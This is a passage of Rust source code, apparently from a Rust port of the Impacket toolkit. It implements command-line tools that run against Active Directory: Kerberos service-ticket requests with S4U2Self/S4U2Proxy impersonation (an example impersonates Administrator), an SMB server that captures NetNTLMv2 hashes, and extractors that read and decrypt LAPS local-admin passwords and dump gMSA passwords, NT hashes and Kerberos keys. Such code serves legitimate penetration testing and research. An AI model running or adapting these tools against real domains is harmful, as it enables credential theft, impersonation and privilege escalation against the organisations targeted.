    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Performing simple LDAP bind as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] Bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful");
    } else {
        println!("[*] Performing anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = custom_base.unwrap_or_else(|| domain_to_base_dn(&spec.domain));
    let mut session = impacket_ldap::LdapShellSession::new(client, base_dn, spec.domain.clone(), spec.username.clone());
    if let Err(e) = session.init() {
        eprintln!("[-] Warning initializing RootDSE: {}", e);
    }

    if let Some(cmd) = single_cmd {
        match session.dispatch_command(&cmd) {
            Ok(output) => {
                print!("{}", output);
            }
            Err(e) => {
                eprintln!("[-] Command execution failed: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    println!("[*] Type 'help' for available commands, 'exit' to quit.");
    let stdin = std::io::stdin();
    let mut stdout = std::io::stdout();
    let _ = session.run_repl(&mut stdin.lock(), &mut stdout);
}

fn cmd_get_st(args: &[String]) {
    use impacket_krb5::get_tgs_live;
    use impacket_krb5::tgs::{decrypt_u2u_ticket_enc_part, extract_session_key_from_as_rep, Krb5TgsReq};
    use impacket_krb5::{get_tgt_live, KerberosEType, KdcAsResponse, CCache};
    use std::time::SystemTime;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs getST <TARGET> -spn <SPN> [-impersonate <USER>] [-u2u <SERVER_TGT>] [-hashes LM:NT] [-save]");
        eprintln!("  Requests a Kerberos Service Ticket via TGS-REQ, S4U (S4U2Self + S4U2Proxy), or U2U (ENC-TICKET-IN-SKEY)");
        eprintln!("  Examples:");
        eprintln!("    impacket-rs getST corp.contoso.com/websvc:Pass@kdc -spn cifs/target.corp.contoso.com");
        eprintln!("    impacket-rs getST corp.contoso.com/websvc:Pass@kdc -spn cifs/target.corp.contoso.com -impersonate Administrator -save");
        eprintln!("    impacket-rs getST corp.contoso.com/client:Pass@kdc -spn server$ -u2u server.ccache -save");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut spn: Option<String> = None;
    let mut impersonate_user: Option<String> = None;
    let mut u2u_tgt_file: Option<String> = None;
    let mut save_ccache = false;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-spn" if i + 1 < args.len() => {
                spn = Some(args[i + 1].clone());
                i += 2;
            }
            "-impersonate" if i + 1 < args.len() => {
                impersonate_user = Some(args[i + 1].clone());
                i += 2;
            }
            "-u2u" if i + 1 < args.len() => {
                u2u_tgt_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-save" => {
                save_ccache = true;
                i += 1;
            }
            _ => i += 1,
        }
    }

    let target_spn = match spn {
        Some(s) => s,
        None => {
            eprintln!("[-] Missing mandatory parameter: -spn <SPN>");
            std::process::exit(1);
        }
    };

    let kdc_host = spec.effective_target_ip();
    println!("[*] Requesting TGT from KDC at {}:88 for '{}'...", kdc_host, spec.username);

    let nt_hash: [u8; 16] = if let Some(h) = &spec.hashes {
        h.nt
    } else if let Some(p) = &spec.password {
        compute_ntlm_hashes(p.expose_secret()).nt
    } else {
        eprintln!("[-] getST needs a password or -hashes :NT");
        std::process::exit(1);
    };

    let (tgt_ticket, enc_part_cipher) = match get_tgt_live(
        spec.effective_target_ip(),
        88,
        &spec.domain,
        &spec.username,
        &nt_hash,
        DEFAULT_TIMEOUT,
    ) {
        Ok(KdcAsResponse::AsRep {
            ticket,
            enc_part_cipher,
            ..
        }) => (ticket, enc_part_cipher),
        Ok(KdcAsResponse::Error { error_code, .. }) => {
            eprintln!(
                "[-] KDC returned error during TGT acquisition: 0x{:X} ({})",
                error_code.0,
                error_code.name()
            );
            std::process::exit(1);
        }
        Err(e) => {
            eprintln!("[-] Failed to acquire TGT: {}", e);
            std::process::exit(1);
        }
    };

    println!("[+] Acquired TGT successfully.");
    let (session_etype, session_key) = match extract_session_key_from_as_rep(&enc_part_cipher, &nt_hash) {
        Ok(k) => k,
        Err(e) => {
            eprintln!("[-] Failed to decrypt TGS session key: {}", e);
            std::process::exit(1);
        }
    };

    let now_unix = SystemTime::now()
        .duration_since(SystemTime::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(1_700_000_000);

    let (final_rep, final_client) = if let Some(ref imp_user) = impersonate_user {
        println!("[*] Executing S4U2Self: requesting ticket for '{}' to service '{}'...", imp_user, spec.username);
        let mut s4u_self_req = Krb5TgsReq::new(
            &spec.domain,
            &spec.username,
            &spec.username,
            &tgt_ticket,
            &session_key,
            session_etype,
            &[KerberosEType::Rc4Hmac, KerberosEType::Aes256CtsHmacSha1_96],
        );
        s4u_self_req.s4u2self_user = Some(imp_user.clone());

        let s4u_self_rep = match get_tgs_live(kdc_host, 88, &s4u_self_req, now_unix, DEFAULT_TIMEOUT) {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] S4U2Self failed: {}", e);
                std::process::exit(1);
            }
        };
        println!("[+] S4U2Self ticket received for '{}'.", imp_user);

        println!("[*] Executing S4U2Proxy: requesting ticket for '{}' to target SPN '{}'...", imp_user, target_spn);
        let mut s4u_proxy_req = Krb5TgsReq::new(
            &spec.domain,
            &spec.username,
            &target_spn,
            &tgt_ticket,
            &session_key,
            session_etype,
            &[KerberosEType::Rc4Hmac, KerberosEType::Aes256CtsHmacSha1_96],
        );
        s4u_proxy_req.additional_tickets = vec![s4u_self_rep.ticket_raw.clone()];

        let s4u_proxy_rep = match get_tgs_live(kdc_host, 88, &s4u_proxy_req, now_unix, DEFAULT_TIMEOUT) {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] S4U2Proxy failed: {}", e);
                std::process::exit(1);
            }
        };
        println!("[+] S4U2Proxy ticket successfully acquired for target SPN '{}'!", target_spn);
        (s4u_proxy_rep, imp_user.clone())
    } else if let Some(ref u2u_path) = u2u_tgt_file {
        println!("[*] Reading target server TGT from '{}' for User-to-User (U2U) authentication...", u2u_path);
        let raw_bytes = match std::fs::read(u2u_path) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Failed to read server TGT file '{}': {}", u2u_path, e);
                std::process::exit(1);
            }
        };
        let ccache = if raw_bytes.first() == Some(&0x76) {
            match CCache::from_kirbi(&raw_bytes) {
                Ok(c) => c,
                Err(e) => {
                    eprintln!("[-] Failed to parse .kirbi file: {}", e);
                    std::process::exit(1);
                }
            }
        } else {
            match CCache::parse(&raw_bytes) {
                Ok(c) => c,
                Err(e) => {
                    eprintln!("[-] Failed to parse .ccache file: {}", e);
                    std::process::exit(1);
                }
            }
        };

        let cred = match ccache.credentials.first() {
            Some(c) => c,
            None => {
                eprintln!("[-] No credentials found in server TGT container");
                std::process::exit(1);
            }
        };

        let server_tgt_bytes = cred.ticket.clone();
        let server_session_key = cred.key.keyvalue.clone();
        let server_session_etype = cred.key.keytype as i32;

        println!("[*] Requesting U2U Service Ticket (ENC-TICKET-IN-SKEY) for target '{}'...", target_spn);
        let mut tgs_req = Krb5TgsReq::new(
            &spec.domain,
            &spec.username,
            &target_spn,
            &tgt_ticket,
            &session_key,
            session_etype,
            &[KerberosEType::Rc4Hmac, KerberosEType::Aes256CtsHmacSha1_96],
        );
        tgs_req.with_u2u(server_tgt_bytes);

        let rep = match get_tgs_live(kdc_host, 88, &tgs_req, now_unix, DEFAULT_TIMEOUT) {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] U2U Service Ticket request failed: {}", e);
                std::process::exit(1);
            }
        };
        println!("[+] U2U Service Ticket acquired successfully!");

        if let Ok(plain_enc) = decrypt_u2u_ticket_enc_part(&rep.ticket_raw, &server_session_key, server_session_etype) {
            println!("[+] Successfully decrypted U2U ticket enc-part using server TGT session key ({} bytes).", plain_enc.len());
        }

        (rep, spec.username.clone())
    } else {
        println!("[*] Requesting standard Service Ticket for SPN '{}'...", target_spn);
        let tgs_req = Krb5TgsReq::new(
            &spec.domain,
            &spec.username,
            &target_spn,
            &tgt_ticket,
            &session_key,
            session_etype,
            &[KerberosEType::Rc4Hmac, KerberosEType::Aes256CtsHmacSha1_96],
        );
        let rep = match get_tgs_live(kdc_host, 88, &tgs_req, now_unix, DEFAULT_TIMEOUT) {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] Service Ticket request failed: {}", e);
                std::process::exit(1);
            }
        };
        println!("[+] Service Ticket acquired successfully!");
        (rep, spec.username.clone())
    };

    println!("  Service Realm  : {}", final_rep.ticket_realm);
    println!("  Service SName  : {}", final_rep.ticket_sname.join("/"));
    println!("  Ticket EType   : {}", final_rep.ticket_enc_etype);
    println!("  Cipher Length  : {} bytes", final_rep.ticket_enc_cipher.len());

    if save_ccache {
        let filename = format!("{}.ccache", final_client);
        let ccache = final_rep.to_ccache(&spec.domain, &final_client, &session_key, session_etype as u16);
        if let Err(e) = std::fs::write(&filename, ccache.to_bytes()) {
            eprintln!("[-] Failed to save ccache: {}", e);
        } else {
            println!("[+] Saved service ticket to '{}'", filename);
        }
    }
}

fn cmd_smbserver(args: &[String]) {
    print!("{}", version::BANNER);
    if args.len() < 2 {
        println!("Usage: smbserver <SHARE_NAME> <SHARE_PATH> [options]");
        println!();
        println!("Arguments:");
        println!("  SHARE_NAME                 Name of the share exposed to clients (e.g. SHARE, TMP, ROOTS)");
        println!("  SHARE_PATH                 Local directory path exposed by the share");
        println!();
        println!("Options:");
        println!("  -comment <COMMENT>         Share description comment");
        println!("  -port <PORT>               Port to listen on (default: 445)");
        println!("  -interface <IP>            IP address to bind on (default: 0.0.0.0)");
        println!("  -username <USER>           Require specific username for authentication");
        println!("  -password <PASS>           Require specific password for authentication");
        println!("  -hashes [LM:]NT            Require specific NT hash for authentication");
        println!("  -readonly                  Make the share read-only (reject write/delete operations)");
        return;
    }

    let share_name = &args[0];
    let share_path = &args[1];

    let mut comment = "Impacket-RS Share".to_string();
    let mut port = 445u16;
    let mut interface = "0.0.0.0".to_string();
    let mut username: Option<String> = None;
    let mut password: Option<String> = None;
    let mut nt_hash: Option<[u8; 16]> = None;
    let mut read_only = false;

    let mut i = 2;
    while i < args.len() {
        match args[i].as_str() {
            "-comment" if i + 1 < args.len() => {
                comment = args[i + 1].clone();
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse::<u16>() {
                    port = p;
                }
                i += 2;
            }
            "-interface" | "-ip" if i + 1 < args.len() => {
                interface = args[i + 1].clone();
                i += 2;
            }
            "-username" | "-user" if i + 1 < args.len() => {
                username = Some(args[i + 1].clone());
                i += 2;
            }
            "-password" | "-pass" if i + 1 < args.len() => {
                password = Some(args[i + 1].clone());
                i += 2;
            }
            "-hashes" if i + 1 < args.len() => {
                let h_str = &args[i + 1];
                let nt_hex = if let Some(idx) = h_str.find(':') {
                    &h_str[idx + 1..]
                } else {
                    h_str.as_str()
                };
                if let Ok(bytes) = impacket_core::decode_hex(nt_hex) {
                    if bytes.len() == 16 {
                        let mut arr = [0u8; 16];
                        arr.copy_from_slice(&bytes);
                        nt_hash = Some(arr);
                    }
                }
                i += 2;
            }
            "-readonly" | "-read-only" => {
                read_only = true;
                i += 1;
            }
            _ => {
                i += 1;
            }
        }
    }

    if let (Some(ref pass), None) = (&password, nt_hash) {
        nt_hash = Some(compute_ntlm_hashes(pass).nt);
    }

    let p = std::path::Path::new(share_path);
    if !p.exists() {
        eprintln!("[-] Local path '{}' does not exist", share_path);
        return;
    }

    let allow_anonymous = username.is_none() && nt_hash.is_none();
    let config = SmbServerConfig {
        listen_addr: interface,
        listen_port: port,
        username: username.clone(),
        password: password.clone(),
        nt_hash,
        allow_anonymous,
        shares: vec![
            SmbShare::new_ipc(),
            SmbShare::new_disk(share_name, p, &comment, read_only),
        ],
        ..Default::default()
    };

    println!("[*] Initializing Impacket-RS pure-Rust SMB2 server...");
    println!("  Share name : {}", share_name);
    println!("  Local path : {}", p.display());
    println!("  Read-only  : {}", read_only);
    if let Some(ref u) = username {
        println!("  Auth user  : {}", u);
    }
    println!("  Listen     : {}:{}", config.listen_addr, config.listen_port);

    let server = SmbServer::new(config);
    let cb = std::sync::Arc::new(|hash: &str| {
        println!("\n[+] Captured NetNTLMv2 Hash:");
        println!("    {}", hash);
    });

    if let Err(e) = server.run_with_callback(Some(cb)) {
        eprintln!("[-] SMB server error: {}", e);
    }
}

// ----------------------------------------------------------------------------
// Group 1 Tool Implementations
// ----------------------------------------------------------------------------

fn cmd_get_laps_password(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs GetLAPSPassword <TARGET> [-computer <NAME>] [-port <PORT>] [-l2key <HEX>] [-history]");
        std::process::exit(1);
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };
    let mut port: u16 = 389;
    let mut target_computer: Option<String> = None;
    let mut manual_l2_key: Option<Vec<u8>> = None;
    let mut include_history = false;
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-computer" if i + 1 < args.len() => {
                target_computer = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            "-l2key" if i + 1 < args.len() => {
                match impacket_core::decode_hex(&args[i + 1]) {
                    Ok(k) => manual_l2_key = Some(k),
                    Err(e) => {
                        eprintln!("[-] Invalid hex string for -l2key: {}", e);
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            "-history" => {
                include_history = true;
                i += 1;
            }
            _ => i += 1,
        }
    }
    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);
    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };
    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };
    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Performing LDAP bind as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful");
    } else {
        println!("[*] Performing anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = domain_to_base_dn(&spec.domain);
    let filter = if let Some(ref c) = target_computer {
        let comp_filter = if c.ends_with('$') { c.clone() } else { format!("{}$", c) };
        filter_and(&[
            filter_equality("objectCategory", "computer"),
            filter_equality("sAMAccountName", &comp_filter),
        ])
    } else {
        filter_and(&[
            filter_equality("objectCategory", "computer"),
            filter_or(&[
                filter_present("ms-Mcs-AdmPwd"),
                filter_present("msLAPS-Password"),
                filter_present("msLAPS-EncryptedPassword"),
                filter_present("msLAPS-EncryptedPasswordHistory"),
            ]),
        ])
    };

    let attributes = [
        "sAMAccountName",
        "dNSHostName",
        "ms-Mcs-AdmPwd",
        "ms-Mcs-AdmPwdExpirationTime",
        "msLAPS-Password",
        "msLAPS-PasswordExpirationTime",
        "msLAPS-EncryptedPassword",
        "msLAPS-EncryptedPasswordHistory",
    ];
    println!("[*] Querying LAPS and Windows LAPS attributes under '{}'...", base_dn);
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, &filter, &attributes) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] LDAP search failed: {}", e);
            std::process::exit(1);
        }
    };

    if entries.is_empty() {
        println!("[-] No LAPS passwords found matching query.");
        return;
    }

    let cred = credential_from(&spec).map_err(CoreError::ProtocolError);
    let mut l2_cache: std::collections::HashMap<([u8; 16], i32, i32, i32), Vec<u8>> =
        std::collections::HashMap::new();

    let mut resolve_l2_key = |root_id: &[u8; 16], l0: i32, l1: i32, l2: i32| -> Result<Vec<u8>, CoreError> {
        if let Some(ref k) = manual_l2_key {
            return Ok(k.clone());
        }
        let cache_key = (*root_id, l0, l1, l2);
        if let Some(k) = l2_cache.get(&cache_key) {
            return Ok(k.clone());
        }
        let cred_val = match &cred {
            Ok(c) => c,
            Err(e) => {
                return Err(CoreError::ProtocolError(format!(
                    "Cannot connect to DC MS-GKDI without credentials: {}",
                    e
                )))
            }
        };
        println!("[*] Connecting to DC over MS-GKDI (\\PIPE\\protected_storage) to fetch L2 key...");
        let mut transport = SmbPipeTransport::connect(
            host,
            &spec.domain,
            &spec.username,
            cred_val,
            "protected_storage",
            GKDI_INTERFACE_UUID,
            GKDI_VERSION_MAJOR,
            GKDI_VERSION_MINOR,
            spec.compat_profile,
            DEFAULT_TIMEOUT,
        )?;
        let mut gkdi = GkdiClient::new(&mut transport);
        let env = gkdi.get_key(None, Some(root_id), l0, l1, l2)?;
        match env.l2_key {
            Some(k) => {
                println!("[+] Successfully retrieved L2 key from DC KDS service ({} bytes)", k.len());
                l2_cache.insert(cache_key, k.clone());
                Ok(k)
            }
            None => Err(CoreError::ProtocolError(
                "GKDI response did not contain an L2 key".into(),
            )),
        }
    };

    println!("\n{:<25} {:<24} {:<30} {:<24}", "Computer Name", "LAPS Type", "Password", "Expiration");
    println!("{:-<25} {:-<24} {:-<30} {:-<24}", "", "", "", "");
    for entry in entries {
        let sam = entry.get_string("sAMAccountName").unwrap_or_else(|| "<unknown>".into());
        let dns = entry.get_string("dNSHostName").unwrap_or(sam);

        // 1. Legacy LAPS
        if let Some(pwd) = entry.get_string("ms-Mcs-AdmPwd") {
            let exp_raw = entry.get_string("ms-Mcs-AdmPwdExpirationTime").unwrap_or_default();
            let exp_str = format_filetime_str(&exp_raw);
            println!("{:<25} {:<24} {:<30} {:<24}", dns, "Legacy LAPS", pwd, exp_str);
        }

        // 2. Cleartext Windows LAPS
        if let Some(laps_pwd) = entry.get_string("msLAPS-Password") {
            let exp_raw = entry.get_string("msLAPS-PasswordExpirationTime").unwrap_or_default();
            let exp_str = format_filetime_str(&exp_raw);
            let disp_pwd = if let Ok(parsed) = impacket_sam::parse_laps_json(&laps_pwd, 0) {
                if !parsed.password.is_empty() {
                    parsed.password
                } else {
                    laps_pwd
                }
            } else if let Some(p_idx) = laps_pwd.find(r#""p":""#) {
                let rest = &laps_pwd[p_idx + 5..];
                if let Some(end_idx) = rest.find('"') {
                    rest[..end_idx].to_string()
                } else {
                    laps_pwd
                }
            } else {
                laps_pwd
            };
            println!("{:<25} {:<24} {:<30} {:<24}", dns, "Windows LAPS", disp_pwd, exp_str);
        }

        // 3. Encrypted Windows LAPS v2
        if let Some(enc_bytes) = entry.get_first_raw("msLAPS-EncryptedPassword") {
            match impacket_sam::LapsEncryptedBlob::parse(enc_bytes) {
                Ok(blob) => {
                    let exp_raw = entry.get_string("msLAPS-PasswordExpirationTime").unwrap_or_default();
                    let exp_str = format_filetime_str(&exp_raw);
                    match resolve_l2_key(&blob.root_key_id, blob.l0_index, blob.l1_index, blob.l2_index) {
                        Ok(l2_key) => {
                            match impacket_sam::decrypt_laps_blob(&blob, &l2_key) {
                                Ok(res) => {
                                    let disp_type = if !res.account_name.is_empty() {
                                        format!("Windows LAPS ({})", res.account_name)
                                    } else {
                                        "Windows LAPS v2".into()
                                    };
                                    println!("{:<25} {:<24} {:<30} {:<24}", dns, disp_type, res.password, exp_str);
                                }
                                Err(e) => {
                                    println!("{:<25} {:<24} {:<30} {:<24}", dns, "Windows LAPS v2", format!("[Decrypt error: {}]", e), exp_str);
                                }
                            }
                        }
                        Err(e) => {
                            println!("{:<25} {:<24} {:<30} {:<24}", dns, "Windows LAPS v2", format!("[GKDI error: {}]", e), exp_str);
                        }
                    }
                }
                Err(e) => {
                    println!("{:<25} {:<24} {:<30} {:<24}", dns, "Windows LAPS v2", format!("[Parse error: {}]", e), "");
                }
            }
        }

        // 4. Encrypted Windows LAPS v2 History
        if include_history {
            if let Some(hist_slices) = entry.get_raw("msLAPS-EncryptedPasswordHistory") {
                for hist_bytes in hist_slices {
                    if let Ok(blob) = impacket_sam::LapsEncryptedBlob::parse(hist_bytes) {
                        let exp_str = if blob.timestamp != 0 {
                            format_filetime_str(&blob.timestamp.to_string())
                        } else {
                            "<history>".into()
                        };
                        if let Ok(l2_key) = resolve_l2_key(&blob.root_key_id, blob.l0_index, blob.l1_index, blob.l2_index) {
                            if let Ok(res) = impacket_sam::decrypt_laps_blob(&blob, &l2_key) {
                                let disp_type = if !res.account_name.is_empty() {
                                    format!("LAPS Hist ({})", res.account_name)
                                } else {
                                    "Windows LAPS Hist".into()
                                };
                                println!("{:<25} {:<24} {:<30} {:<24}", dns, disp_type, res.password, exp_str);
                            }
                        }
                    }
                }
            }
        }
    }
}

fn cmd_get_gmsa_password(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs getGMSAPassword <TARGET> [-account <NAME>] [-port <PORT>] [-raw <HEX>]");
        std::process::exit(1);
    }

    let mut raw_hex: Option<String> = None;
    let mut target_account: Option<String> = None;
    let mut port: u16 = 389;
    let mut target_str: Option<String> = None;

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-account" if i + 1 < args.len() => {
                target_account = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            "-raw" if i + 1 < args.len() => {
                raw_hex = Some(args[i + 1].clone());
                i += 2;
            }
            arg if !arg.starts_with('-') && target_str.is_none() => {
                target_str = Some(arg.to_string());
                i += 1;
            }
            _ => i += 1,
        }
    }

    // 1. Offline Mode (-raw <HEX>)
    if let Some(hex_str) = raw_hex {
        println!("[*] Parsing MSDS-MANAGEDPASSWORD_BLOB (offline mode)...");
        let raw_bytes = match impacket_core::decode_hex(&hex_str) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Invalid hex string for -raw: {}", e);
                std::process::exit(1);
            }
        };
        let blob = match impacket_sam::ManagedPasswordBlob::parse(&raw_bytes) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Failed to parse MSDS-MANAGEDPASSWORD_BLOB: {}", e);
                std::process::exit(1);
            }
        };

        println!("[*] Blob Version: {}", blob.version);
        let q_days = blob.query_interval / (10_000_000 * 86_400);
        let u_days = blob.unchanged_interval / (10_000_000 * 86_400);
        println!("[*] Query Password Interval: {} days ({} ticks)", q_days, blob.query_interval);
        println!("[*] Unchanged Password Interval: {} days ({} ticks)", u_days, blob.unchanged_interval);
        println!("[+] Current Password: {}", blob.current_password);
        println!("[+] Current NT Hash:  {}", blob.current_nt_hash_hex());

        if let Some(ref prev_pwd) = blob.previous_password {
            println!("[+] Previous Password: {}", prev_pwd);
            println!("[+] Previous NT Hash:  {}", blob.previous_nt_hash_hex().unwrap_or_default());
        }

        if let Some(ref acc) = target_account {
            let sam = if acc.ends_with('$') { acc.clone() } else { format!("{}$", acc) };
            let domain = target_str
                .as_deref()
                .and_then(|t| TargetSpec::parse(t).ok())
                .map(|s| s.domain)
                .unwrap_or_default();
            if !domain.is_empty() {
                let salt = format!("{}{}", domain.to_uppercase(), sam);
                let aes256 = string_to_key_aes256(&blob.current_password, &salt, 4096);
                let aes128 = string_to_key_aes128(&blob.current_password, &salt, 4096);
                println!("[*] Kerberos Salt: {}", salt);
                println!("[*] Kerberos Key (AES-256): {}", impacket_core::encode_hex(&aes256));
                println!("[*] Kerberos Key (AES-128): {}", impacket_core::encode_hex(&aes128));
            }
        }
        return;
    }

    // 2. Online Mode via LDAP
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);
    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };
    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Performing LDAP bind as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful");
    } else {
        println!("[*] Performing anonymous LDAP bind...");
        if let Err(e) = client.bind_simple("", "") {
            eprintln!("[-] Anonymous bind failed: {}", e);
            std::process::exit(1);
        }
    }

    let base_dn = domain_to_base_dn(&spec.domain);
    let filter = if let Some(ref acc) = target_account {
        let acc_with_dollar = if acc.ends_with('$') { acc.clone() } else { format!("{}$", acc) };
        filter_and(&[
            filter_equality("objectClass", "msDS-GroupManagedServiceAccount"),
            filter_or(&[
                filter_equality("sAMAccountName", acc),
                filter_equality("sAMAccountName", &acc_with_dollar),
            ]),
        ])
    } else {
        filter_equality("objectClass", "msDS-GroupManagedServiceAccount")
    };

    let attributes = [
        "sAMAccountName",
        "dNSHostName",
        "description",
        "objectSid",
        "msDS-ManagedPassword",
        "msDS-GroupMSAMembership",
    ];
    println!("[*] Querying gMSA accounts under '{}'...", base_dn);
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, &filter, &attributes) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] LDAP search failed: {}", e);
            std::process::exit(1);
        }
    };

    if entries.is_empty() {
        println!("[-] No Group Managed Service Accounts (gMSA) found matching query.");
        return;
    }

    println!("[+] Found {} gMSA account(s)\n", entries.len());

    for entry in entries {
        let sam = entry.get_string("sAMAccountName").unwrap_or_else(|| "<unknown>".into());
        let dns = entry.get_string("dNSHostName").unwrap_or_default();
        let desc = entry.get_string("description").unwrap_or_default();
        let sid_str = entry
            .get_first_raw("objectSid")
            .and_then(|b| RpcSid::from_le_bytes(b).ok())
            .map(|s| s.to_string())
            .unwrap_or_default();

        println!("================================================================================");
        println!("Account:     {}", sam);
        if !dns.is_empty() {
            println!("DNS Name:    {}", dns);
        }
        if !sid_str.is_empty() {
            println!("Object SID:  {}", sid_str);
        }
        if !desc.is_empty() {
            println!("Description: {}", desc);
        }
        println!("--------------------------------------------------------------------------------");

        if let Some(raw_blob) = entry.get_first_raw("msDS-ManagedPassword") {
            match impacket_sam::ManagedPasswordBlob::parse(raw_blob) {
                Ok(blob) => {
                    let q_days = blob.query_interval / (10_000_000 * 86_400);
                    let u_days = blob.unchanged_interval / (10_000_000 * 86_400);
                    println!("[*] Blob Version: {}", blob.version);
                    println!("[*] Query Password Interval: {} days ({} ticks)", q_days, blob.query_interval);
                    println!("[*] Unchanged Password Interval: {} days ({} ticks)", u_days, blob.unchanged_interval);
                    println!("[+] Current Password: {}", blob.current_password);
                    println!("[+] Current NT Hash:  {}", blob.current_nt_hash_hex());

                    if let Some(ref prev_pwd) = blob.previous_password {
                        println!("[+] Previous Password: {}", prev_pwd);
                        println!("[+] Previous NT Hash:  {}", blob.previous_nt_hash_hex().unwrap_or_default());
                    }

                    let domain = if !spec.domain.is_empty() {
                        spec.domain.to_uppercase()
                    } else {
                        "DOMAIN".into()
                    };
                    let salt = format!("{}{}", domain, sam);
                    let aes256 = string_to_key_aes256(&blob.current_password, &salt, 4096);
                    let aes128 = string_to_key_aes128(&blob.current_password, &salt, 4096);
                    println!("[*] Kerberos Salt: {}", salt);
                    println!("[*] Kerberos Key (AES-256): {}", impacket_core::encode_hex(&aes256));
                    println!("[*] Kerberos Key (AES-128): {}", impacket_core::encode_hex(&aes128));
                }
                Err(e) => {
                    println!("[-] Failed to parse msDS-ManagedPassword blob: {}", e);
                }
            }
        } else {
            println!("[-] msDS-ManagedPassword attribute not returned (Access Denied / Insufficient Rights)");
        }

        if let Some(sd_bytes) = entry.get_first_raw("msDS-GroupMSAMembership") {
            match impacket_ldap::SecurityDescriptor::parse(sd_bytes) {
                Ok(sd) => {
                    if let Some(ref dacl) = sd.dacl {
                        println!("[*] Authorized Principals in msDS-GroupMSAMembership DACL ({} ACEs):", dacl.aces.len());
                        for ace in &dacl.aces {
                            println!("    -> Trustee SID: {} (Type: 0x{:02X}, Mask: 0x{:08X})", ace.sid, ace.ace_type, ace.mask);
                        }
                    } else {
                        println!("[*] msDS-GroupMSAMembership has no DACL (empty)");
                    }
                }
                Err(e) => {
                    println!("[-] Failed to parse msDS-GroupMSAMembership SecurityDescriptor: {}", e);
                }
            }
        }
        println!();
    }
}

fn cmd_check_ldap_status(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs CheckLDAPStatus <TARGET> [-port <PORT>]");
        std::process::exit(1);
    }
    let target = &args[0];
    let mut port: u16 = 389;
    let mut i = 1;
